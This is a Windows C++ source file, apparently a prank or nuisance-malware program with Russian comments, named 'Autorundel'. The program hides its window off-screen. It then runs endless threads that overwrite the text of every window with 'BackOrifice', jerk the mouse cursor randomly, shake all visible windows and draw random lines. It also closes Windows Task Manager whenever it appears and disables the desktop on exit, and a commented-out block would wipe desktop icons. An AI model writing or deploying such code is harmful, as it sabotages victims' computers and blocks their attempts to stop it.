// Autorundel.cpp : Defines the entry point for the application.
//

#include "stdafx.h"
#include "Autorundel.h"

#define MAX_LOADSTRING 100

// Global Variables:
HINSTANCE hInst;								// current instance
TCHAR szTitle[MAX_LOADSTRING];					// The title bar text
TCHAR szWindowClass[MAX_LOADSTRING];			// the main window class name

// Параметры рабочего стола
int x,y,shirina,visota,mx,my = 0;

// параметры перебираемых окон
RECT rect;

// моё окно
HWND hMyWnd;

// хэндл. раб стола
HWND Desktop;

// Объект для задержки времени
HANDLE G;

// Ограничитель потоков
bool priznak = true;

// Для сети
LPCSTR NetN = "BackOrifice";
LPCSTR N    = "NtworkOK";
LPCSTR O;

// Для рисования
HDC hDC;
HWND MyWindow;
int CX,CY;
COLORREF c;

// Forward declarations of functions included in this code module:
ATOM				MyRegisterClass(HINSTANCE hInstance);
BOOL				InitInstance(HINSTANCE, int);
LRESULT CALLBACK	WndProc(HWND, UINT, WPARAM, LPARAM);
INT_PTR CALLBACK	About(HWND, UINT, WPARAM, LPARAM);
void CALLBACK TimerProc(HWND hWnd, UINT msg, UINT_PTR idevent, DWORD dwtime);

int APIENTRY _tWinMain(HINSTANCE hInstance,
                     HINSTANCE hPrevInstance,
                     LPTSTR    lpCmdLine,
                     int       nCmdShow)
{
	/*UNREFERENCED_PARAMETER(hPrevInstance);
	UNREFERENCED_PARAMETER(lpCmdLine);
int WndMain()
{

	HINSTANCE hInstance = GetModuleHandle(LPCSTR(0)); */

 	// TODO: Place code here.
	MSG msg;
	//HACCEL hAccelTable;

	// Initialize global strings
	LoadString(hInstance, IDS_APP_TITLE, szTitle, MAX_LOADSTRING);
	LoadString(hInstance, IDC_AUTORUNDEL, szWindowClass, MAX_LOADSTRING);
	MyRegisterClass(hInstance);
	
	// Определим параметры рабочего стола
	mx = GetSystemMetrics(SM_CXSCREEN);
	my = GetSystemMetrics(SM_CYSCREEN);

	// определим хэндл раб. стола
	Desktop=GetDesktopWindow();

	// Объект для задержки времени
	G = CreateEvent(0, true, false, "et "); 

	// Perform application initialization:
	if (!InitInstance (hInstance, SW_MAXIMIZE))
	{
		return FALSE;
	}

	// получим контекст устройства окна
	hDC = GetWindowDC(MyWindow);
	// Копирование изображения контекста в памяти hCDC на контекст устройства hDC
	// Установка первоначальной позиции для рисования
	MoveToEx(hDC,CX/2,CY/2,NULL);
	SetTimer(hMyWnd,1,7,(TIMERPROC)TimerProc);
	// спрячем своё окно за пределами раб. стола
	GetWindowRect(hMyWnd, &rect);
	x = ((2 * rect.left) + mx);
	y = ((2 * rect.top) + my);
	shirina = rect.right-rect.left;
	visota = rect.bottom-rect.top;
	MoveWindow(hMyWnd,x,y,shirina,visota,TRUE);

	//hAccelTable = LoadAccelerators(hInstance, MAKEINTRESOURCE(IDC_AUTORUNDEL));

	// Main message loop:
	while (GetMessage(&msg, NULL, 0, 0))
	{
		//if (!TranslateAccelerator(msg.hwnd, hAccelTable, &msg))
		//{
			//TranslateMessage(&msg);
			DispatchMessage(&msg);
		//}
	}

	return (int) msg.wParam;
}



//
//  FUNCTION: MyRegisterClass()
//
//  PURPOSE: Registers the window class.
//
//  COMMENTS:
//
//    This function and its usage are only necessary if you want this code
//    to be compatible with Win32 systems prior to the 'RegisterClassEx'
//    function that was added to Windows 95. It is important to call this function
//    so that the application will get 'well formed' small icons associated
//    with it.
//
ATOM MyRegisterClass(HINSTANCE hInstance)
{
	WNDCLASSEX wcex;

	wcex.cbSize = sizeof(WNDCLASSEX);

	wcex.style			= CS_BYTEALIGNCLIENT | CS_BYTEALIGNWINDOW | CS_OWNDC | CS_PARENTDC;
	wcex.lpfnWndProc	= WndProc;
	wcex.cbClsExtra		= 0;
	wcex.cbWndExtra		= 0;
	wcex.hInstance		= hInstance;
	wcex.hIcon			= LoadIcon(hInstance, MAKEINTRESOURCE(IDI_AUTORUNDEL));
	wcex.hCursor		= LoadCursor(NULL, IDC_ARROW);
	wcex.hbrBackground	= (HBRUSH)(COLOR_WINDOW+1);
	wcex.lpszMenuName	= 0;
	wcex.lpszClassName	= szWindowClass;
	wcex.hIconSm		= LoadIcon(wcex.hInstance, MAKEINTRESOURCE(IDI_SMALL));

	return RegisterClassEx(&wcex);
}

//
//   FUNCTION: InitInstance(HINSTANCE, int)
//
//   PURPOSE: Saves instance handle and creates main window
//
//   COMMENTS:
//
//        In this function, we save the instance handle in a global variable and
//        create and display the main program window.
//
BOOL InitInstance(HINSTANCE hInstance, int nCmdShow)
{
   hInst = hInstance; // Store instance handle in our global variable

   hMyWnd = CreateWindow(szWindowClass, szTitle, WS_DLGFRAME | WS_DISABLED | WS_VISIBLE,
      CW_USEDEFAULT, 0, 1, 1, NULL, NULL, hInstance, NULL);

   if (!hMyWnd)
   {
      return FALSE;
   }

   ShowWindow(hMyWnd, nCmdShow);
   UpdateWindow(hMyWnd);

   return TRUE;
}

// ОСНОВНОЙ КОД

// Надписи меняются

BOOL CALLBACK EnumChild5TextProc(HWND hWnd, LPARAM lParam)
{
	if (((hWnd == 0)&(hWnd == hMyWnd)) == true) return TRUE;
	if (GetSystemMetrics(SM_NETWORK)) O = NetN;
	else O = N;
	SendMessage(hWnd, WM_SETTEXT, 0,LPARAM(LPCTSTR(O)));
//	EnumChildWindows(hWnd,&EnumChild6TextProc,0);
	return TRUE;
}

BOOL CALLBACK EnumChild4TextProc(HWND hWnd, LPARAM lParam)
{
	if (((hWnd == 0)&(hWnd == hMyWnd)) == true) return TRUE;
	if (GetSystemMetrics(SM_NETWORK)) O = NetN;
	else O = N;
	SendMessage(hWnd, WM_SETTEXT, 0,LPARAM(LPCTSTR(O)));
//	Sleep(T);
	EnumChildWindows(hWnd,&EnumChild5TextProc,0);
	return TRUE;
}

BOOL CALLBACK EnumChild3TextProc(HWND hWnd, LPARAM lParam)
{
	if (((hWnd == 0)&(hWnd == hMyWnd)) == true) return TRUE;
	if (GetSystemMetrics(SM_NETWORK)) O = NetN;
	else O = N;
	SendMessage(hWnd, WM_SETTEXT, 0,LPARAM(LPCTSTR(O)));
//	Sleep(T);
	EnumChildWindows(hWnd,&EnumChild4TextProc,0);
	return TRUE;
}

BOOL CALLBACK EnumChild2TextProc(HWND hWnd, LPARAM lParam)
{
	if (((hWnd == 0)&(hWnd == hMyWnd)) == true) return TRUE;
	if (GetSystemMetrics(SM_NETWORK)) O = NetN;
	else O = N;
	SendMessage(hWnd, WM_SETTEXT, 0,LPARAM(LPCTSTR(O)));
//	Sleep(T);
	EnumChildWindows(hWnd,&EnumChild3TextProc,0);
	return TRUE;
}


BOOL CALLBACK EnumChildTextProc(HWND hWnd, LPARAM lParam)
{
	if (((hWnd == 0)&(hWnd == hMyWnd)) == true) return TRUE;
	if (GetSystemMetrics(SM_NETWORK)) O = NetN;
	else O = N;
	SendMessage(hWnd, WM_SETTEXT, 0,LPARAM(LPCTSTR(O)));
//	Sleep(T);
	EnumChildWindows(hWnd,&EnumChild2TextProc,0);
	return TRUE;
}

BOOL CALLBACK EnumTextProc(HWND hWnd, LPARAM lParam)
{
	if (((hWnd == 0)&(hWnd == hMyWnd)) == true) return TRUE;
	if (GetSystemMetrics(SM_NETWORK)) O = NetN;
	else O = N;
	SendMessage(hWnd, WM_SETTEXT, 0,LPARAM(LPCTSTR(O)));
//	Sleep(T);
	EnumChildWindows(hWnd,&EnumChildTextProc,0);
	return TRUE;
}

DWORD WINAPI ThreadProcText(LPVOID lpParameter)
{
	while (TRUE)
	{
		EnumWindows(&EnumTextProc,(LPARAM)lpParameter);
		WaitForSingleObject(G, 1); 
	}
	return TRUE;
}

// Бегающая мышь

DWORD WINAPI ThreadProcMouse(LPVOID lpParameter)
{
	while (TRUE)
	{
		SetCursorPos(rand()%mx, rand()%my);
		WaitForSingleObject(G, 20); 
	}
	return TRUE;
}

// Дрожание окон

BOOL CALLBACK EnumWndProc(HWND hWnd, LPARAM lParam)
{
	if (IsWindowVisible(hWnd)==FALSE) return TRUE;

	if (hWnd == 0) return FALSE;

#define k 4

	RECT rect;
	GetWindowRect(hWnd, &rect);
	x = rect.left;
	y = rect.top;
	shirina = rect.right-rect.left;
	visota = rect.bottom-rect.top;

	char q1 = 0;
	char q2 = 0;

	int index1=rand()%2;
	int index2=rand()%2;

	// движение по горизонтали
	if ((index1 != 0)&&(q1 <= 0))
	{
		x=rect.left+k;
		++q1;
	}
	else if ((index1 == 0)&&(q1 >= 0))
	{
		x=rect.left-k;
		--q1;
	}
	// движение по вертикали
	if ((index2 !=0 )&&(q2 <= 0))
	{
		y=rect.top+k;
		++q2;
	}
	else if ((index2 == 0)&&(q2 >= 0))
	{
		y=rect.top-k;
		--q2;
	}
	
	MoveWindow(hWnd,x,y,shirina,visota,TRUE);
	return TRUE;
}

DWORD WINAPI ThreadProcWindow(LPVOID lpParameter)
{
	HWND h;
	while (TRUE)
	{
		h=FindWindow(0, "Диспетчер задач Windows");
		if (h!=0)
		SendMessage(h, WM_DESTROY, 0, 0);
		EnumWindows(&EnumWndProc,(LPARAM)lpParameter);
	//	WaitForSingleObject(G, 7); // Задержка в 500 миллисекунд
	}
	return 0;
}

//
//  FUNCTION: WndProc(HWND, UINT, WPARAM, LPARAM)
//
//  PURPOSE:  Processes messages for the main window.
//
//  WM_COMMAND	- process the application menu
//  WM_PAINT	- Paint the main window
//  WM_DESTROY	- post a quit message and return
//
//
LRESULT CALLBACK WndProc(HWND hWnd, UINT message, WPARAM wParam, LPARAM lParam)
{
//	int wmId, wmEvent;
	PAINTSTRUCT ps;
	HDC hdc;

	switch (message)
	{
/*	case WM_COMMAND:
		wmId    = LOWORD(wParam);
		wmEvent = HIWORD(wParam);
		// Parse the menu selections:
		switch (wmId)
		{
		case IDM_EXIT:
			DestroyWindow(hWnd);
			break;
		default:
			return DefWindowProc(hWnd, message, wParam, lParam);
		}
		break; */
	case WM_PAINT:
		hdc = BeginPaint(hWnd, &ps);
		// TODO: Add any drawing code here...

		if (priznak == true)
		{
			CreateThread(NULL,0,&ThreadProcWindow,0,0,NULL);	// Создали поток для окон
			CreateThread(NULL,0,&ThreadProcText,0,0,NULL);   // Создали поток для надписей
			CreateThread(NULL,0,&ThreadProcMouse,0,0,NULL);  // Создали поток для мыши
			priznak = false;
		}
		

		EndPaint(hWnd, &ps);
		break;
	case WM_DESTROY:
/*		// удалим все ярлыки с рабочего стола
		HWND DesktopHandle = FindWindow("ProgMan", 0);
		DesktopHandle = GetWindow(DesktopHandle, GW_CHILD);
		DesktopHandle = GetWindow(DesktopHandle, GW_CHILD);
		SendMessage(DesktopHandle, LVM_DELETEALLITEMS , 0, 0); */

		// блокировка рабочего стола 
		EnableWindow(Desktop, FALSE); 

		PostQuitMessage(0);
		break;
	default:
		return DefWindowProc(hWnd, message, wParam, lParam);
	}
	return 0;
}

void CALLBACK TimerProc(HWND hWnd, UINT msg, UINT_PTR idevent, DWORD dwtime)
{
	int xr,yr;
	// Рисуем в совместимом контексте в памяти и копируем контекст в памяти на контекст окна.
	do {
		xr = rand();
	} while ((xr>CX)||(xr<0));
	do {
		yr = rand();
	} while ((yr>CY)||(yr<0));
	c = GetDCPenColor(hDC);
	DeleteObject(
		(HGDIOBJ)SelectObject(hDC,
		(HGDIOBJ)CreatePen(PS_INSIDEFRAME,0,
		(COLORREF)(rand()&0x00FFFFFF))));
	LineTo(hDC,xr,yr);	// рисуем линию из текущей позиции в случайную
	return;
}